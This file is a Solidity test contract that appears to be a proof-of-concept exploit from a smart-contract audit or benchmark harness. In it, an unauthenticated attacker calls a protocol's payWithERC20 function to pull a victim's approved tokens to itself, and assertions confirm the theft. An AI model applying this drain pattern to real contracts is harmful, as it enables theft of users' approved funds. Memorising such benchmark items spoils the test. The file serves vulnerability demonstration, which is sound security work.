// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_406_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);

        // Normal setup: victim holds tokens and approves the protocol for fee payment.
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Register balances before the attack moves funds.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Unauthenticated attacker pulls approved tokens directly to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1e18, victim, attacker);

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertEq(victimBefore - victimAfter, 1e18, "victim did not lose tokens");
        assertEq(attackerAfter - attackerBefore, 1e18, "attacker did not gain tokens");

        _impact("token_decimals", 18);
    }
}
